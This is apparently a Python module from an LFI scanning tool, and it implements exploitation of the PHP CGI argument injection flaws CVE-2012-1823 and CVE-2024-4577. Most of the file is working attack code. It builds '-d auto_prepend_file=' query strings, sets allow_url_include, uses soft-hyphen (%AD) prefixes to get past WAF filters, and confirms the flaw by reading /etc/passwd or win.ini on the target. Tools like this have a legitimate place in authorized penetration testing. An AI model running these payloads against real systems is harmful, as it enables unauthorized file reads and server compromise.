# BTteaLFI
# Copyright (C) 2024-2027 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import base64
from lib.techniques.base import BaseTechnique, Finding
from lib.logger import random_string


class PhpCgiTechnique(BaseTechnique):
    """Detect PHP CGI argument injection via file read.

    CVE-2012-1823:
        When PHP runs as CGI and the query string contains no literal
        ``=``, PHP treats the query string (split on ``+``) as CLI
        arguments.  Detection: send ``?-s`` and check for PHP source
        display, then verify with file read via ``auto_prepend_file``.

    CVE-2024-4577:
        The fix for CVE-2012-1823 rejects query strings whose
        URL-decoded form starts with ``-``.  On Windows, the soft
        hyphen ``\\xAD`` (``%AD``) is mapped to ``-`` via Best-Fit
        character mapping, bypassing the check.  Only the **first**
        ``-d`` needs ``%AD``; subsequent ones use normal ``-d``.
        Detection: request known ``php-cgi.exe`` paths and verify
        with file read.

    Both CVEs require ``cgi.force_redirect=0`` and
    ``cgi.redirect_status_env`` to be set for the CGI handler
    to process the request without a redirect check.
    """

    technique_id = 'CGI'
    technique_name = 'PHP CGI'

    PHP_CGI_EXE_PATHS = [
        '/php-cgi/php-cgi.exe',
        '/cgi-bin/php-cgi.exe',
        '/php-cgi.exe',
    ]

    # %AD + letter → Best-Fit maps to the corresponding CLI switch.
    # %ADd is the primary; others bypass WAFs that only block %ADd.
    SOFT_HYPHEN_PREFIXES = [
        '%ADd', '%ADC', '%ADn', '%ADa', '%ADe',
        '%ADi', '%ADl', '%ADm', '%ADq', '%ADv', '%ADw',
    ]

    INCLUDE_DIRECTIVES = ['auto_prepend_file', 'auto_append_file']

    DETECT_FILES_WINDOWS = [
        ('C:/windows/win.ini', ['[fonts]', 'for 16-bit app support']),
    ]
    DETECT_FILES_LINUX = [
        ('/etc/passwd', ['root:']),
    ]

    def test(self, parts, injection_index, http_method, param_label=None):
        param_name = param_label or f'#{injection_index + 1}*'
        return self._run_cgi_tests(param_name)

    def test_parameterless(self):
        """Test CGI argument injection without any LFI injection point."""
        return self._run_cgi_tests('N/A')

    def _run_cgi_tests(self, param_name):
        if self.config.backend_app not in ('php', 'all'):
            return None

        msg = "testing PHP CGI argument injection (CVE-2012-1823 / CVE-2024-4577)"
        if self._should_skip(msg):
            return None
        self.logger.info(msg)

        result = self._test_cve_2012_1823(param_name)
        if result:
            return result

        result = self._test_cve_2024_4577(param_name)
        if result:
            return result

        return None

    # ------------------------------------------------------------------
    # Query builder
    # ------------------------------------------------------------------

    def _build_cgi_query(self, value, first_d='-d',
                         need_url_include=False,
                         include_directive='auto_prepend_file'):
        q = (f'{first_d}+cgi.force_redirect%3d0'
             f'+-d+cgi.redirect_status_env')
        if need_url_include:
            q += '+-d+allow_url_include%3d1'
        q += f'+-d+{include_directive}%3d{value}'
        return q

    def _get_detect_files(self):
        """Return detection file list based on detected OS."""
        os_type = self.config.os_type
        if os_type == 'windows':
            return self.DETECT_FILES_WINDOWS
        elif os_type == 'linux':
            return self.DETECT_FILES_LINUX
        else:
            return self.DETECT_FILES_WINDOWS + self.DETECT_FILES_LINUX

    # ------------------------------------------------------------------
    # CVE-2012-1823: PHP CGI argument injection
    # ------------------------------------------------------------------

    def _test_cve_2012_1823(self, param_name):
        """Detect PHP CGI via ``?-s`` source display, then verify
        with file read via ``auto_prepend_file``."""
        target = self.config.target.parsed_url
        base_url = f'{target.protocol}://{target.netloc}{target.uri}'

        self.logger.info(
            "checking if target runs PHP CGI (CVE-2012-1823)")
        check_url = f'{base_url}?-s'

        self.logger.payload(check_url)
        resp = self.client.send_request(url_override=check_url)
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None

        body = resp.body
        is_cgi = any(kw in body for kw in (
            '<?php', '<?=', '<code>', '<span style="color:'))

        if not is_cgi:
            self.logger.info(
                "target does not appear to be PHP CGI "
                "(no source display via ?-s)")
            return None

        self.logger.info(
            "PHP CGI detected (source display via ?-s)", bold=True)

        # Verify with file read
        for directive in self.INCLUDE_DIRECTIVES:
            for file_path, markers in self._get_detect_files():
                query = self._build_cgi_query(
                    file_path, include_directive=directive)
                exploit_url = f'{base_url}?{query}'
                self.logger.payload(exploit_url)

                resp2 = self.client.send_request(
                    url_override=exploit_url)
                if resp2 == 'Q':
                    return 'Q'

                if resp2 and resp2 != '':
                    if any(m in resp2.body for m in markers):
                        self.logger.info(
                            f"target is vulnerable to CVE-2012-1823"
                            f" — file read confirmed via PHP CGI "
                            f"argument injection "
                            f"({directive}, read {file_path})!",
                            bold=True)
                        return Finding(
                            http_method='GET',
                            param_name=param_name,
                            technique_type='CVE-2012-1823 (PHP CGI)',
                            payload=query,
                            move=0,
                            extra={
                                'include_directive': directive,
                            },
                        )

        self.logger.info(
            "PHP CGI detected but file read failed "
            "(auto_prepend_file/auto_append_file "
            "may be restricted)")
        return None

    # ------------------------------------------------------------------
    # CVE-2024-4577: soft hyphen bypass (Windows)
    # ------------------------------------------------------------------

    def _test_cve_2024_4577(self, param_name):
        """Detect ``php-cgi.exe`` via 500 response, then verify
        with file read via ``auto_prepend_file``."""
        target = self.config.target.parsed_url
        origin = f'{target.protocol}://{target.netloc}'

        self.logger.info(
            "checking for php-cgi.exe (CVE-2024-4577)")

        cgi_path = None
        for path in self.PHP_CGI_EXE_PATHS:
            check_url = f'{origin}{path}'

            self.logger.payload(check_url)
            resp = self.client.send_request(url_override=check_url)
            if resp == 'Q':
                return 'Q'
            if not resp or resp == '':
                continue

            if resp.status_code == 500:
                cgi_path = path
                self.logger.info(
                    f"php-cgi.exe found at '{path}' "
                    f"(500 response)", bold=True)
                break

        if not cgi_path:
            self.logger.info("php-cgi.exe not found")
            return None

        # Verify with file read — try each include directive
        # and soft hyphen prefix
        for directive in self.INCLUDE_DIRECTIVES:
            for prefix in self.SOFT_HYPHEN_PREFIXES:
                for file_path, markers in self._get_detect_files():
                    query = self._build_cgi_query(
                        file_path, first_d=prefix,
                        include_directive=directive)
                    exploit_url = f'{origin}{cgi_path}?{query}'

                    self.logger.info(
                        f"attempting CVE-2024-4577 file read "
                        f"({file_path}, prefix {prefix}, "
                        f"{directive})")
                    self.logger.payload(exploit_url)

                    resp2 = self.client.send_request(
                        url_override=exploit_url)
                    if resp2 == 'Q':
                        return 'Q'

                    if resp2 and resp2 != '':
                        if any(m in resp2.body for m in markers):
                            self.logger.info(
                                f"target is vulnerable to "
                                f"CVE-2024-4577 — file read "
                                f"confirmed via PHP CGI argument "
                                f"injection bypass "
                                f"(prefix {prefix}, {directive}) "
                                f"(read {file_path})!",
                                bold=True)
                            return Finding(
                                http_method='GET',
                                param_name=param_name,
                                technique_type=(
                                    'CVE-2024-4577 (PHP CGI)'),
                                payload=query,
                                move=0,
                                extra={
                                    'cgi_path': cgi_path,
                                    'soft_hyphen_prefix': prefix,
                                    'include_directive': directive,
                                },
                            )

        self.logger.info(
            "php-cgi.exe found but CVE-2024-4577 file read failed")
        return None
